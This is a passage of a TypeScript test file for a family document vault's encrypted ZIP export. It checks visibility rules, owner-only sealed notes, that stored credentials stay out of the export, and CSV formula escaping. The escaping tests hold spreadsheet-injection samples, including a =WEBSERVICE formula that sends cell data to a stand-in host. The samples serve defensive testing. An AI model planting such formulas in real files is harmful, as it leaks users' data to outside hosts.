import { randomUUID } from 'node:crypto';
import { inflateRawSync } from 'node:zlib';
import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { Readable } from 'node:stream';
import { pipeline } from 'node:stream/promises';
import {
  deriveKey,
  EncryptStream,
  EnvKeyProvider,
  MAILBOX_PASSWORD_PURPOSE,
  SMS_PASSWORD_PURPOSE,
  memberPhotoBinding,
  newKey,
  noLongerNeededBinding,
  ScopeKeys,
  sealBytes,
  sealEmergency,
  sealIdentity,
  sealMailboxPassword,
  sealPrivate,
  sealSmsPassword,
  sealShareLinkCopy,
  sealVersionExtra,
  SHARE_LINK_COPY_PURPOSE,
  unwrapKey,
  wrapKey,
} from '@fdv/crypto';
import { createDb, createPool, withSystem, type Db } from '@fdv/db';
import type { IdentityFields } from '@fdv/shared';
import { createTestDatabase, testAdminUrl, type TestDatabase } from '@fdv/db/testing';
import { LocalAdapter } from '@fdv/storage';
import pg from 'pg';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { buildExport, csvCell, identityRecord, markdownText } from './export.js';
import { decryptToBuffer } from './process-version.js';

const MASTER = 'worker-test-master-key-with-32-bytes-or-more';

/** Reads a ZIP without a library: central directory, then each entry inflated. */
function zipEntries(zip: Buffer): Map<string, Buffer> {
  const out = new Map<string, Buffer>();
  const eocd = zip.lastIndexOf(Buffer.from([0x50, 0x4b, 0x05, 0x06]));
  let p = zip.readUInt32LE(eocd + 16);
  while (zip.readUInt32LE(p) === 0x02014b50) {
    const method = zip.readUInt16LE(p + 10);
    const compressed = zip.readUInt32LE(p + 20);
    const nameLen = zip.readUInt16LE(p + 28);
    const extraLen = zip.readUInt16LE(p + 30);
    const commentLen = zip.readUInt16LE(p + 32);
    const local = zip.readUInt32LE(p + 42);
    const name = zip.subarray(p + 46, p + 46 + nameLen).toString('utf8');
    const dataStart = local + 30 + zip.readUInt16LE(local + 26) + zip.readUInt16LE(local + 28);
    const data = zip.subarray(dataStart, dataStart + compressed);
    out.set(name, method === 8 ? inflateRawSync(data) : Buffer.from(data));
    p += 46 + nameLen + extraLen + commentLen;
  }
  return out;
}

describe("a person's identity details in an export (5.27)", () => {
  const parts = {
    shared: {
      given_name: 'Sara',
      ids: [{ id: 'p1', kind: 'passport' as const, number: 'P-1', document_id: 'doc-seen' }],
      custom: [{ id: 'c1', label: 'PIN', value: '1234', hidden: true }],
    },
    only_me: { notes: 'hers alone' },
  };
  const seen = (id: string) => id === 'doc-seen';

  it("somebody else's: the shared part as the app shows it, and never their Only me part", () => {
    expect(identityRecord({ id: 'sara', display_name: 'Sara' }, parts, 'me', seen)).toEqual({
      person: 'Sara',
      member_id: 'sara',
      shared: {
        fields: {
          given_name: 'Sara',
          ids: [{ id: 'p1', kind: 'passport', document_id: 'doc-seen' }],
          custom: [{ id: 'c1', label: 'PIN', hidden: true }],
        },
        masked: ['ids.p1', 'custom.c1'],
      },
    });
  });

  it("one's own: both parts, every value; a document the requester may not see is not named", () => {
    expect(
      identityRecord({ id: 'sara', display_name: 'Sara' }, parts, 'sara', () => false),
    ).toEqual({
      person: 'Sara',
      member_id: 'sara',
      shared: {
        fields: {
          given_name: 'Sara',
          ids: [{ id: 'p1', kind: 'passport', number: 'P-1' }],
          custom: [{ id: 'c1', label: 'PIN', value: '1234', hidden: true }],
        },
      },
      only_me: { fields: { notes: 'hers alone' } },
    });
    // Nothing to say: no record.
    expect(identityRecord({ id: 'x', display_name: 'X' }, { shared: {} }, 'me', seen)).toBeNull();
    expect(identityRecord({ id: 'x', display_name: 'X' }, undefined, 'me', seen)).toBeNull();
  });
});

describe('index.csv', () => {
  it('a cell a spreadsheet would run as a formula is written as text', () => {
    expect(csvCell('=WEBSERVICE("https://example.test/?"&A2)')).toBe(
      `"'=WEBSERVICE(""https://example.test/?""&A2)"`,
    );
    expect(csvCell('+44 20 7946 0000')).toBe("'+44 20 7946 0000");
    expect(csvCell('-1+1')).toBe("'-1+1");
    expect(csvCell('@SUM(A1)')).toBe("'@SUM(A1)");
    expect(csvCell('\t=1')).toBe("'\t=1");
    expect(csvCell(['=1', 'tax'])).toBe("'=1 tax");
    // Everything else as it was.
    expect(csvCell('Barclays')).toBe('Barclays');
    expect(csvCell('Smith, Jones & Co')).toBe('"Smith, Jones & Co"');
    expect(csvCell('a\rb')).toBe('"a\rb"');
    expect(csvCell(3)).toBe('3');
    expect(csvCell(null)).toBe('');
  });
});

describe.skipIf(!testAdminUrl())('export.build job', () => {
  let tdb: TestDatabase;
  let db: Db;
  let admin: pg.Pool;
  let vaultDir: string;
  const hh = randomUUID();
  let ownerMember: string;
  let ownerAccount: string;
  let otherMember: string;
  const keys = new ScopeKeys(new EnvKeyProvider(MASTER));

  beforeAll(async () => {
    tdb = await createTestDatabase();
    db = createDb(createPool(tdb.appUrl, 3));
    admin = new pg.Pool({ connectionString: tdb.adminUrl, max: 1 });
    vaultDir = await mkdtemp(path.join(tmpdir(), 'fdv-export-vault-'));
    await admin.query('insert into household (id, name) values ($1, $2)', [hh, 'Export household']);
    ownerMember = (
      await admin.query<{ id: string }>(
        "insert into member (household_id, display_name) values ($1, 'Mansoor') returning id",
        [hh],
      )
    ).rows[0]?.id as string;
    otherMember = (
      await admin.query<{ id: string }>(
        "insert into member (household_id, display_name) values ($1, 'Sana') returning id",
        [hh],
      )
    ).rows[0]?.id as string;
    ownerAccount = (
      await admin.query<{ id: string }>(
        "insert into account (email) values ('o@x.test') returning id",
      )
    ).rows[0]?.id as string;
    await admin.query(
      "insert into account_household (account_id, household_id, member_id, role) values ($1, $2, $3, 'owner')",
      [ownerAccount, hh, ownerMember],
    );
    await withSystem(db, hh, async (trx) => {
      await keys.mintHouseholdKeys(trx, hh);
      await keys.mintMemberKey(trx, hh, ownerMember, null);
      await keys.mintMemberKey(trx, hh, otherMember, null);
      const v = await trx
        .insertInto('vault')
        .values({ household_id: hh, kind: 'local', label: 'test', status: 'ok' })
        .returning('id')
        .executeTakeFirstOrThrow();
      await trx
        .updateTable('household')
        .set({ active_vault_id: v.id })
        .where('id', '=', hh)
        .execute();
    });
  }, 60_000);
  afterAll(async () => {
    await db.destroy();
    await admin.end();
    await tdb.drop();
    await rm(vaultDir, { recursive: true, force: true });
  });

  async function addDoc(
    title: string,
    visibility: 'household' | 'adults' | 'private',
    owner: string,
    content: string,
    category = 'identity',
    details: { type_key?: string; extra?: Record<string, unknown>; notes?: string } = {},
  ) {
    return withSystem(db, hh, async (trx) => {
      const doc = await trx
        .insertInto('document')
        .values({
          household_id: hh,
          title,
          owner_member_id: owner,
          visibility,
          category,
          expires_on: '2031-03-31',
          expires_precision: 'month',
          identifier: 'ID-1',
          ...(details.type_key ? { type_key: details.type_key } : {}),
          ...(details.extra ? { extra: JSON.stringify(details.extra) } : {}),
          ...(details.notes ? { notes: details.notes } : {}),
        })
        .returning('id')
        .executeTakeFirstOrThrow();
      const scope = await keys.unwrap(
        trx,
        visibility === 'private'
          ? { householdId: hh, kind: 'member', memberId: owner }
          : { householdId: hh, kind: visibility },
      );
      // An Only me document's notes and details, sealed as 0.5.8 keeps them.
      if (visibility === 'private' && (details.notes || details.extra)) {
        await trx
          .updateTable('document')
          .set({
            ...sealPrivate(scope.key, doc.id, {
              notes: details.notes ?? null,
              extra: details.extra ?? {},
            }),
            notes: null,
            extra: '{}',
          })
          .where('id', '=', doc.id)
          .execute();
      }
      const fileKey = newKey();
      const key = `${hh}/${doc.id}/1/x.pdf.enc`;
      const enc = new EncryptStream(fileKey);
      const [put] = await Promise.all([
        new LocalAdapter(vaultDir).put(key, enc),
        pipeline(Readable.from([Buffer.from(content)]), enc),
      ]);
      const vault = await trx.selectFrom('vault').select('id').executeTakeFirstOrThrow();
      await trx
        .insertInto('document_version')
        .values({
          household_id: hh,
          document_id: doc.id,
          version_no: 1,
          filename: 'file.pdf',
          mime: 'application/pdf',
          byte_size: content.length,
          sha256: Buffer.alloc(32),
          cipher_bytes: put.bytes,
          cipher_sha256: Buffer.from(put.sha256, 'hex'),
          storage_key: key,
          vault_id: vault.id,
          file_key_wrapped: wrapKey(fileKey, scope.key, `version:${doc.id}`),
          wrapped_by_scope: scope.id,
        })
        .execute();
      return doc.id;
    });
  }

  it('builds a ZIP with originals by category and three indexes, honouring visibility', async () => {
    const passport = await addDoc("Mansoor's passport", 'household', ownerMember, 'PASSPORT BYTES');
    await addDoc('Home insurance', 'adults', ownerMember, 'POLICY BYTES', 'insurance');
    await addDoc('My private note', 'private', ownerMember, 'PRIVATE BYTES', 'legal');
    await addDoc("Sana's private note", 'private', otherMember, 'NOT FOR OWNER', 'legal');
    // The household mailbox set up in Settings (0.9.0, O1): its app password
    // is never in an export, plain or sealed, nor its server or sign-in.
    const mailboxPassword = `export-pw-${randomUUID()}`;
    const sealedPassword = sealMailboxPassword(
      deriveKey(MASTER, MAILBOX_PASSWORD_PURPOSE),
      mailboxPassword,
      hh,
      { host: 'imap.export.test', port: 993, username: 'mailbox-signin@export.test' },
    );
    await admin.query(
      `insert into mail_in_mailbox (household_id, host, username, password_encrypted)
       values ($1, 'imap.export.test', 'mailbox-signin@export.test', $2)
       on conflict (household_id) do update set password_encrypted = $2`,
      [hh, sealedPassword],
    );
    // The household's SMS Gate set up in Settings (0.9.0, SMS1): its
    // password, its address and sign-in, and a mobile number, likewise.
    const smsPassword = `export-sms-${randomUUID()}`;
    const sealedSms = sealSmsPassword(deriveKey(MASTER, SMS_PASSWORD_PURPOSE), smsPassword, hh, {
      mode: 'local',
      baseUrl: 'http://192.168.77.5:8080',
      username: 'sms-signin-export',
    });
    await admin.query(
      `insert into sms_settings (household_id, mode, base_url, username, password_encrypted)
       values ($1, 'local', 'http://192.168.77.5:8080', 'sms-signin-export', $2)
       on conflict (household_id) do update set password_encrypted = $2`,
      [hh, sealedSms],
    );
    await admin.query(
      `insert into member_phone (member_id, household_id, number) values ($1, $2, '+447700900987')
       on conflict (member_id) do nothing`,
      [ownerMember, hh],
    );
    // A link to the passport, and the copy kept to show its maker again
    // (0.9.0, 0084): never in an export, the link and its PIN neither plain
    // nor sealed.
    const linkToken = `export-link-${randomUUID()}`;
    const shareId = randomUUID();
    const sealedLink = sealShareLinkCopy(
      deriveKey(MASTER, SHARE_LINK_COPY_PURPOSE),
      { token: linkToken, pin: '7319' },
      hh,
      shareId,
    );
    await admin.query(
      `insert into share_link (id, household_id, document_id, token_hash, created_by, expires_at,
                               link_copy_sealed)
       values ($1, $2, $3, $4, $5, now() + interval '7 days', $6)`,
      [shareId, hh, passport, Buffer.from(randomUUID()), ownerAccount, sealedLink],
    );

    const exportId = await withSystem(db, hh, (trx) =>
      trx
        .insertInto('export')
        .values({ household_id: hh, requested_by: ownerAccount })
        .returning('id')
        .executeTakeFirstOrThrow(),
    ).then((r) => r.id);
    const log: Array<Record<string, unknown>> = [];
    await buildExport(
      {
        db,
        keys,
        credentialsKey: deriveKey(MASTER, 'vault-credentials'),
        localRoot: vaultDir,
        log: (level, msg, extra) => log.push({ level, msg, ...extra }),
      },
      { household_id: hh, export_id: exportId },
    );

    const row = await withSystem(db, hh, (trx) =>
      trx.selectFrom('export').selectAll().where('id', '=', exportId).executeTakeFirstOrThrow(),
    );
    expect(row.state).toBe('done');
    expect(row.document_count).toBe(3); // Sana's private note is not the owner's to export
    expect(row.storage_key).toBe(`${hh}/exports/${exportId}.zip.enc`);

    // The stored object is ciphertext, under the requester's own key (0.5.8);
    // decrypting it yields a real ZIP.
    const memberKey = await withSystem(db, hh, (trx) =>
      keys.unwrap(trx, { householdId: hh, kind: 'member', memberId: ownerMember }),
    );
    const fileKey = unwrapKey(row.file_key_wrapped as Buffer, memberKey.key, `export:${exportId}`);
    const zip = await decryptToBuffer(
      new LocalAdapter(vaultDir),
      row.storage_key as string,
      fileKey,
    );
    expect(zip.subarray(0, 2).toString()).toBe('PK');
    expect(zip.length).toBe(Number(row.byte_size));

    const entries = zipEntries(zip);
    const names = [...entries.keys()].sort();
    expect(names).toEqual(
      [
        'README.txt',
        "identity/Mansoor's passport.pdf",
        'index.csv',
        'index.html',
        'index.json',
        'insurance/Home insurance.pdf',
        'legal/My private note.pdf',
      ].sort(),
    );
    const all = Buffer.concat([...entries.values()]);
    expect(all.includes(Buffer.from('NOT FOR OWNER'))).toBe(false);
    for (const secret of [
      Buffer.from(mailboxPassword),
      sealedPassword,
      Buffer.from(sealedPassword.toString('hex')),
      Buffer.from(sealedPassword.toString('base64')),
      Buffer.from('mailbox-signin@export.test'),
      Buffer.from('imap.export.test'),
      Buffer.from(smsPassword),
      sealedSms,
      Buffer.from(sealedSms.toString('hex')),
      Buffer.from(sealedSms.toString('base64')),
      Buffer.from('sms-signin-export'),
      Buffer.from('192.168.77.5'),
      Buffer.from('7700900987'),
      Buffer.from(linkToken),
      sealedLink,
      Buffer.from(sealedLink.toString('hex')),
      Buffer.from(sealedLink.toString('base64')),
    ]) {
      expect(all.includes(secret)).toBe(false);
    }
    expect(entries.get('legal/My private note.pdf')?.toString()).toBe('PRIVATE BYTES');
    expect(entries.get("identity/Mansoor's passport.pdf")?.toString()).toBe('PASSPORT BYTES');
    // The indexes carry the facts a person would need without the app.
    const index = JSON.parse(entries.get('index.json')?.toString() ?? '{}') as {
      documents: Array<{ title: string; expires: string; person: string; file: string }>;
    };
    expect(index.documents.find((d) => d.title === "Mansoor's passport")).toMatchObject({
      expires: 'March 2031',
      person: 'Mansoor',
      file: "identity/Mansoor's passport.pdf",
    });
    expect(entries.get('index.csv')?.toString()).toContain(
      'Home insurance,,insurance,Mansoor,adults',
    );
    expect(entries.get('index.html')?.toString()).toContain('<td>March 2031</td>');
  }, 60_000);

  it('a document whose file was removed for good, or is not there, is listed without it; the export is made (5.24)', async () => {
    const removed = await addDoc('Restored without its file', 'household', ownerMember, 'GONE');
    const vanished = await addDoc('Removed as it was built', 'household', ownerMember, 'GONE TOO');
    const kept = await addDoc('Still has its file', 'household', ownerMember, 'STILL HERE');
    const keyOf = async (id: string) =>
      (
        await admin.query<{ storage_key: string }>(
          'select storage_key from document_version where document_id = $1',
          [id],
        )
      ).rows[0]?.storage_key as string;
    // A restore from before its removal marked it (restore.ts); the other's
    // object went as the export was made, with no mark.
    await new LocalAdapter(vaultDir).delete(await keyOf(removed));
    await admin.query(
      'update document_version set file_removed_at = now() where document_id = $1',
      [removed],
    );
    await new LocalAdapter(vaultDir).delete(await keyOf(vanished));

    const exportId = await withSystem(db, hh, (trx) =>
      trx
        .insertInto('export')
        .values({ household_id: hh, requested_by: ownerAccount })
        .returning('id')
        .executeTakeFirstOrThrow(),
    ).then((r) => r.id);
    await buildExport(
      {
        db,
        keys,
        credentialsKey: deriveKey(MASTER, 'vault-credentials'),
        localRoot: vaultDir,
        log: () => undefined,
      },
      { household_id: hh, export_id: exportId },
    );
    const row = await withSystem(db, hh, (trx) =>
      trx.selectFrom('export').selectAll().where('id', '=', exportId).executeTakeFirstOrThrow(),
    );
    expect(row.error).toBeNull();
    expect(row.state).toBe('done');
    const memberKey = await withSystem(db, hh, (trx) =>
      keys.unwrap(trx, { householdId: hh, kind: 'member', memberId: ownerMember }),
    );
    const entries = zipEntries(
      await decryptToBuffer(
        new LocalAdapter(vaultDir),
        row.storage_key as string,
        unwrapKey(row.file_key_wrapped as Buffer, memberKey.key, `export:${exportId}`),
      ),
    );
    const index = JSON.parse(entries.get('index.json')?.toString() ?? '{}') as {
      documents: Array<{ document_id: string; file: string | null; file_note: string | null }>;
    };
    const of = (id: string) => index.documents.find((d) => d.document_id === id);
    expect(of(removed)).toMatchObject({ file: null, file_note: 'The file was removed for good.' });
    expect(of(vanished)).toMatchObject({
      file: null,
      file_note: 'The file was not where your files are kept when this was made.',
    });
    expect(of(kept)).toMatchObject({ file_note: null });
    expect(entries.get(of(kept)?.file as string)?.toString()).toBe('STILL HERE');
    const csvRow = entries
      .get('index.csv')
      ?.toString()
      .split('\n')
      .find((l) => l.startsWith('Restored without its file,'));
    expect(csvRow?.endsWith(',The file was removed for good.')).toBe(true);
    expect(entries.get('index.html')?.toString()).toContain(
      'Restored without its file<br><small>The file was removed for good.</small>',
    );
    // Taken out again, so the tests after this one see the vault as before.
    await admin.query('delete from document where id = any($1::uuid[])', [
      [removed, vanished, kept],
    ]);
  }, 60_000);

  it('detail columns are labelled and formula-guarded', async () => {
    // A type of the household's own, whose field somebody named like a formula.
    const own = 'h_abcdefghij';
    const field = 'h_klmnopqrst';
    await admin.query(
      `insert into document_type (key, label, category, household_id, fields)
       values ($1, 'Season ticket', 'other', $2, $3)`,
      [own, hh, JSON.stringify([{ key: field, label: '=HYPERLINK("x")', kind: 'text' }])],
    );
    await addDoc('Estate car', 'household', ownerMember, 'CAR BYTES', 'property', {
      type_key: 'vehicle_registration',
      extra: { vin: '=2+5', plate: 'AB12 CDE' },
    });
    // The folder it came from (0.9.0, C4), as filing it from a batch keeps it.
    await withSystem(db, hh, (trx) =>
      trx
        .updateTable('document')
        .set({ source_folder: 'Car/2026' })
        .where('title', '=', 'Estate car')
        .execute(),
    );
    await addDoc('Our wills', 'adults', ownerMember, 'WILL BYTES', 'legal', {
      type_key: 'will',
      extra: { last_reviewed: { date: '2026-03-31', precision: 'month' }, executor: '@Sana' },
    });
    await addDoc('Rail pass', 'household', ownerMember, 'PASS BYTES', 'other', {
      type_key: own,
      extra: { [field]: 'Annual', retired_key: true },
    });
    // Kept by a vault before 0.5.7, which took any key: one every object
    // inherits. Other documents have nothing under it, not the inherited one.
    await addDoc('Old receipt', 'household', ownerMember, 'RECEIPT BYTES', 'other', {
      type_key: 'warranty',
      extra: { constructor: 'legacy' },
    });
    // Not the requester's to export: its details are not either.
    await addDoc("Sana's car", 'private', otherMember, 'NOT FOR OWNER', 'property', {
      type_key: 'vehicle_registration',
      extra: { vin: 'SANASVIN0000001' },
    });

    const exportId = await withSystem(db, hh, (trx) =>
      trx
        .insertInto('export')
        .values({ household_id: hh, requested_by: ownerAccount })
        .returning('id')
        .executeTakeFirstOrThrow(),
    ).then((r) => r.id);
    await buildExport(
      {
        db,
        keys,
        credentialsKey: deriveKey(MASTER, 'vault-credentials'),
        localRoot: vaultDir,
        log: () => undefined,
      },
      { household_id: hh, export_id: exportId },
    );
    const row = await withSystem(db, hh, (trx) =>
      trx.selectFrom('export').selectAll().where('id', '=', exportId).executeTakeFirstOrThrow(),
    );
    expect(row.state).toBe('done');
    const memberKey = await withSystem(db, hh, (trx) =>
      keys.unwrap(trx, { householdId: hh, kind: 'member', memberId: ownerMember }),
    );
    const zip = await decryptToBuffer(
      new LocalAdapter(vaultDir),
      row.storage_key as string,
      unwrapKey(row.file_key_wrapped as Buffer, memberKey.key, `export:${exportId}`),
    );
    const entries = zipEntries(zip);

    // index.csv: a column for each detail, named as its type names it, and
    // a name or a value a spreadsheet would run as a formula is written as text.
    const [header = '', ...lines] = (entries.get('index.csv')?.toString() ?? '').split('\n');
    const cols = header.split(',');
    expect(cols.slice(0, 14)).toEqual([
      'title',
      'type_key',
      'category',
      'person',
      'visibility',
      'issued_by',
      'issued',
      'expires',
      'identifier',
      'physical_location',
      // Its place in a cabinet (0.9.0, C3), beside the words.
      'original_place',
      // The folder it came from (0.9.0, C4).
      'source_folder',
      'tags',
      'notes',
    ]);
    expect(cols).toEqual(
      expect.arrayContaining([
        'VIN',
        'Registration plate',
        'Executor',
        'Last reviewed',
        `"'=HYPERLINK(""x"")"`,
        'retired_key',
      ]),
    );
    expect(cols.slice(-5)).toEqual(['file', 'version_no', 'sha256', 'document_id', 'file_note']);
    const cell = (title: string, column: string) =>
      lines.find((l) => l.startsWith(`${title},`))?.split(',')[cols.indexOf(column)];
    expect(cell('Estate car', 'VIN')).toBe("'=2+5");
    expect(cell('Estate car', 'Registration plate')).toBe('AB12 CDE');
    expect(cell('Estate car', 'source_folder')).toBe('Car/2026');
    // And in index.html, under its title (C4).
    expect(entries.get('index.html')?.toString()).toContain(
      '<small>From the folder ‘Car/2026’</small>',
    );
    expect(cell('Our wills', 'source_folder')).toBe('');
    expect(cell('Our wills', 'Executor')).toBe("'@Sana");
    expect(cell('Our wills', 'Last reviewed')).toBe('March 2026');
    expect(cell('Rail pass', `"'=HYPERLINK(""x"")"`)).toBe('Annual');
    expect(cell('Rail pass', 'retired_key')).toBe('Yes');
    expect(cell('Estate car', 'Executor')).toBe('');
    // The old receipt's detail, and nothing inherited for anybody else's.
    expect(cell('Old receipt', 'constructor')).toBe('legacy');
    expect(cell('Estate car', 'constructor')).toBe('');
    expect(entries.get('index.csv')?.toString()).not.toContain('undefined');

    // index.json keeps the details as the vault does, with what each is called.
    const index = JSON.parse(entries.get('index.json')?.toString() ?? '{}') as {
      details: Array<{ key: string; label: string }>;
      documents: Array<{ title: string; extra: Record<string, unknown> }>;
    };
    expect(index.details).toEqual(
      expect.arrayContaining([
        { key: 'vin', label: 'VIN' },
        { key: 'plate', label: 'Registration plate' },
        { key: field, label: '=HYPERLINK("x")' },
      ]),
    );
    expect(index.documents.find((d) => d.title === 'Our wills')?.extra).toEqual({
      last_reviewed: { date: '2026-03-31', precision: 'month' },
      executor: '@Sana',
    });
    // index.html lists them, escaped.
    const page = entries.get('index.html')?.toString() ?? '';
    expect(page).toContain('VIN: =2+5<br>Registration plate: AB12 CDE');
    expect(page).toContain('=HYPERLINK(&quot;x&quot;): Annual');
    expect(page.split('constructor: ')).toHaveLength(2);
    // Somebody else's Only me car is in none of it.
    expect(Buffer.concat([...entries.values()]).includes(Buffer.from('SANASVIN'))).toBe(false);
  }, 60_000);

  /** An export for an account, built, and opened with the key it says it is under. */
  async function exported(account: string) {
    const exportId = await withSystem(db, hh, (trx) =>
      trx
        .insertInto('export')
        .values({ household_id: hh, requested_by: account })
        .returning('id')
        .executeTakeFirstOrThrow(),
    ).then((r) => r.id);
    await buildExport(
      {
        db,
        keys,
        credentialsKey: deriveKey(MASTER, 'vault-credentials'),
        localRoot: vaultDir,
        log: () => undefined,
      },
      { household_id: hh, export_id: exportId },
    );
    const row = await withSystem(db, hh, (trx) =>
      trx.selectFrom('export').selectAll().where('id', '=', exportId).executeTakeFirstOrThrow(),
    );
    expect(row.state).toBe('done');
    const zip = await withSystem(db, hh, async (trx) =>
      decryptToBuffer(
        new LocalAdapter(vaultDir),
        row.storage_key as string,
        unwrapKey(
          row.file_key_wrapped as Buffer,
          await keys.unwrapById(trx, row.wrapped_by_scope as string),
          `export:${exportId}`,
        ),
      ),
    );
    const entries = zipEntries(zip);
    const index = JSON.parse(entries.get('index.json')?.toString() ?? '{}') as {
      documents: Array<{ title: string; notes: string | null; extra: Record<string, unknown> }>;
    };
    return { exportId, row, entries, index, all: Buffer.concat([...entries.values()]) };
  }

  it('sealed notes are opened only for their owner', async () => {
    // Sana signs in too, and asks for an export of her own.
    const sanaAccount = (
      await admin.query<{ id: string }>(
        "insert into account (email) values ('s@x.test') returning id",
      )
    ).rows[0]?.id as string;
    await admin.query(
      "insert into account_household (account_id, household_id, member_id, role) values ($1, $2, $3, 'adult')",
      [sanaAccount, hh, otherMember],
    );
    await addDoc('My sealed will', 'private', ownerMember, 'MY WILL', 'legal', {
      type_key: 'will',
      notes: 'The original is with the solicitor',
      extra: { executor: 'Rahul' },
    });
    await addDoc('Her sealed diary', 'private', otherMember, 'HER DIARY', 'legal', {
      notes: 'Sana keeps this to herself',
    });
    await addDoc('Family recipes', 'household', ownerMember, 'RECIPES', 'other', {
      notes: 'Gran wrote these',
    });

    // Mine, opened for me; hers nowhere, sealed or not.
    const mine = await exported(ownerAccount);
    expect(mine.index.documents.find((d) => d.title === 'My sealed will')).toMatchObject({
      notes: 'The original is with the solicitor',
      extra: { executor: 'Rahul' },
    });
    expect(mine.index.documents.find((d) => d.title === 'Family recipes')?.notes).toBe(
      'Gran wrote these',
    );
    expect(mine.entries.get('index.csv')?.toString()).toContain(
      'The original is with the solicitor',
    );
    expect(mine.all.includes(Buffer.from('Sana keeps'))).toBe(false);

    // Hers, opened for her; mine nowhere.
    const hers = await exported(sanaAccount);
    expect(hers.index.documents.find((d) => d.title === 'Her sealed diary')?.notes).toBe(
      'Sana keeps this to herself',
    );
    expect(hers.index.documents.find((d) => d.title === 'Family recipes')?.notes).toBe(
      'Gran wrote these',
    );
    expect(hers.all.includes(Buffer.from('solicitor'))).toBe(false);
    expect(hers.index.documents.map((d) => d.title)).not.toContain('My sealed will');
  }, 60_000);

  it('a document no longer needed says so: since when, why (an Only me one’s in its owner’s export alone), and what replaced it only where the requester sees it (0.9.0)', async () => {
    let sanaAccount = (
      await admin.query<{ account_id: string }>(
        'select account_id from account_household where member_id = $1',
        [otherMember],
      )
    ).rows[0]?.account_id;
    if (!sanaAccount) {
      sanaAccount = (
        await admin.query<{ id: string }>(
          "insert into account (email) values ('s-nln@x.test') returning id",
        )
      ).rows[0]?.id;
      await admin.query(
        "insert into account_household (account_id, household_id, member_id, role) values ($1, $2, $3, 'adult')",
        [sanaAccount, hh, otherMember],
      );
    }
    const green = await addDoc('Sana green card NLN', 'private', otherMember, 'GREEN', 'identity');
    const ead = await addDoc('Family EAD card NLN', 'household', ownerMember, 'EAD', 'identity');
    const sanas = await addDoc('Sana old permit NLN', 'private', otherMember, 'PERMIT', 'identity');
    await admin.query(
      `update document set no_longer_needed_at = '2026-10-23T10:00:00Z',
              no_longer_needed_reason = 'The green card came', replaced_by = $2
        where id = $1`,
      [ead, green],
    );
    await withSystem(db, hh, async (trx) => {
      const key = await keys.unwrap(trx, {
        householdId: hh,
        kind: 'member',
        memberId: otherMember,
      });
      await trx
        .updateTable('document')
        .set({
          no_longer_needed_at: new Date('2026-10-22T10:00:00Z'),
          no_longer_needed_reason_sealed: sealBytes(
            key.key,
            Buffer.from('Sana’s sealed why', 'utf8'),
            noLongerNeededBinding(sanas),
          ),
        })
        .where('id', '=', sanas)
        .execute();
    });
    type Unneeded = { since: string; reason: string | null; replaced_by: string | null } | null;
    const of = (x: Awaited<ReturnType<typeof exported>>, title: string) =>
      (
        x.index.documents.find((d) => d.title === title) as unknown as
          { no_longer_needed: Unneeded } | undefined
      )?.no_longer_needed;

    // The owner: Sana's green card is not in their export, so not named.
    const mine = await exported(ownerAccount);
    expect(of(mine, 'Family EAD card NLN')).toEqual({
      since: '2026-10-23',
      reason: 'The green card came',
      replaced_by: 'another document',
    });
    expect(mine.entries.get('index.csv')?.toString()).toContain(
      'No longer needed since 23 Oct 2026 · Replaced by another document · The green card came',
    );
    expect(mine.entries.get('index.html')?.toString()).toContain(
      'No longer needed since 23 Oct 2026',
    );
    expect(mine.all.includes(Buffer.from('Sana green card NLN'))).toBe(false);
    expect(mine.all.includes(Buffer.from('sealed why'))).toBe(false);
    // Sana: her green card named; her own sealed why opened, for her.
    const hers = await exported(sanaAccount as string);
    expect(of(hers, 'Family EAD card NLN')?.replaced_by).toBe('Sana green card NLN');
    expect(of(hers, 'Sana old permit NLN')).toEqual({
      since: '2026-10-22',
      reason: 'Sana’s sealed why',
      replaced_by: null,
    });
    // One still needed says nothing of it.
    expect(of(hers, 'Sana green card NLN')).toBeNull();
  }, 60_000);

  it('a renewal under way goes in index.json, index.csv and index.html (0.9.0-dev.105)', async () => {
    const passport = await addDoc(
      'Family passport RUW',
      'household',
      ownerMember,
      'RUW-1',
      'identity',
    );
    const plain = await addDoc('Family licence RUW', 'household', ownerMember, 'RUW-2', 'identity');
    await admin.query(
      `update document set renewal_expected_on = '2027-03-03',
              renewal_marked_at = '2026-12-02T10:00:00Z'
        where id = $1`,
      [passport],
    );
    type Renewal = { since: string; expected_by: string } | null;
    const x = await exported(ownerAccount);
    const of = (title: string) =>
      (
        x.index.documents.find((d) => d.title === title) as unknown as
          { renewal_under_way: Renewal } | undefined
      )?.renewal_under_way;
    expect(of('Family passport RUW')).toEqual({ since: '2026-12-02', expected_by: '2027-03-03' });
    expect(of('Family licence RUW')).toBeNull();
    const words = 'Renewal under way since 2 Dec 2026, expected by 3 Mar 2027';
    expect(x.entries.get('index.csv')?.toString()).toContain(words);
    expect(x.entries.get('index.html')?.toString()).toContain(words);
    expect(plain).toBeTruthy();
  }, 60_000);

  it('each document’s older versions’ own details go in index.json — an Only me one’s opened for its owner, one never kept said so (0.9.0, 0083)', async () => {
    /** An older version before its document's one: its own details kept, or not. */
    const older = async (
      docId: string,
      kept: { extra: Record<string, unknown>; plain?: true } | null,
    ) =>
      withSystem(db, hh, async (trx) => {
        const v = await trx
          .selectFrom('document_version')
          .selectAll()
          .where('document_id', '=', docId)
          .executeTakeFirstOrThrow();
        await trx
          .updateTable('document_version')
          .set({ version_no: 2 })
          .where('id', '=', v.id)
          .execute();
        const doc = await trx
          .selectFrom('document')
          .select(['visibility', 'owner_member_id'])
          .where('id', '=', docId)
          .executeTakeFirstOrThrow();
        const id = randomUUID();
        const key = await keys.unwrap(
          trx,
          doc.visibility === 'private'
            ? { householdId: hh, kind: 'member', memberId: doc.owner_member_id }
            : { householdId: hh, kind: doc.visibility },
        );
        await trx
          .insertInto('document_version')
          .values({
            id,
            household_id: hh,
            document_id: docId,
            version_no: 1,
            filename: 'old.pdf',
            mime: 'application/pdf',
            byte_size: 1,
            sha256: Buffer.alloc(32),
            cipher_bytes: 1,
            cipher_sha256: Buffer.alloc(32),
            storage_key: `${hh}/${docId}/old.enc`,
            vault_id: v.vault_id,
            file_key_wrapped: v.file_key_wrapped,
            wrapped_by_scope: v.wrapped_by_scope,
            ...(kept
              ? {
                  details_kept_at: new Date(),
                  expires_on: '2025-03-01',
                  expires_precision: 'day' as const,
                  identifier: 'OLD-1',
                  ...(doc.visibility === 'private' && !kept.plain
                    ? { extra_sealed: sealVersionExtra(key.key, id, kept.extra) }
                    : { extra: JSON.stringify(kept.extra) }),
                }
              : {}),
          })
          .execute();
      });
